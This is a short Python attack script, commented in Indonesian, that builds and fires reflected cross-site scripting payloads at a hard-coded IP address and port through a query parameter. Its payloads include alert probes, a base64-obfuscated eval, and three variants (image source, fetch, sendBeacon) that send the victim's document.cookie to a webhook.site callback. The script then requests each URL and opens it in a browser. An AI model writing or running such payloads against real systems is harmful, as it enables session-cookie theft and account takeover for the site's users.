import urllib.parse
import requests
import webbrowser
import time

# Target base URL
BASE = "http://202.10.42.145:9020/"

# Ganti dengan URL webhook.site kamu
CALLBACK = "https://webhook.site/12345678-abcd-efgh-ijkl-1234567890ab"

# Daftar payload
payloads = {
    "basic_alert": "alert(1)",
    "domain_alert": "alert(document.domain)",
    "exfil_cookie_img": f"(new Image()).src='{CALLBACK}?c='+document.cookie",
    "exfil_cookie_fetch": f"fetch('{CALLBACK}?c='+document.cookie).catch(()=>{{}})",
    "exfil_cookie_beacon": f"navigator.sendBeacon('{CALLBACK}?c='+document.cookie)",
    "atob_eval": "eval(atob('YWxlcnQoZG9jdW1lbnQuZG9tYWluKQ=='))",  # alert(document.domain)
}

urls = []
for name, payload in payloads.items():
    encoded = urllib.parse.quote(payload, safe="")
    full_url = f"{BASE}?x={encoded}"
    urls.append((name, full_url))

# Save to file
with open("poc_urls.txt", "w") as f:
    for name, url in urls:
        f.write(f"{name}: {url}\n")

print("[+] Generated PoC URLs saved to poc_urls.txt")

# Test with requests
print("\n[+] Testing payloads...\n")
for name, url in urls:
    try:
        r = requests.get(url, timeout=5)
        print(f"[{name}] -> {url} -> HTTP {r.status_code}")
    except Exception as e:
        print(f"[{name}] -> ERROR: {e}")

# Auto-open URLs in default browser
print("\n[+] Opening payloads in browser...\n")
for name, url in urls:
    print(f"[*] Opening {name}...")
    webbrowser.open(url)
    time.sleep(2)  # delay biar ga ngebuka tab terlalu cepat
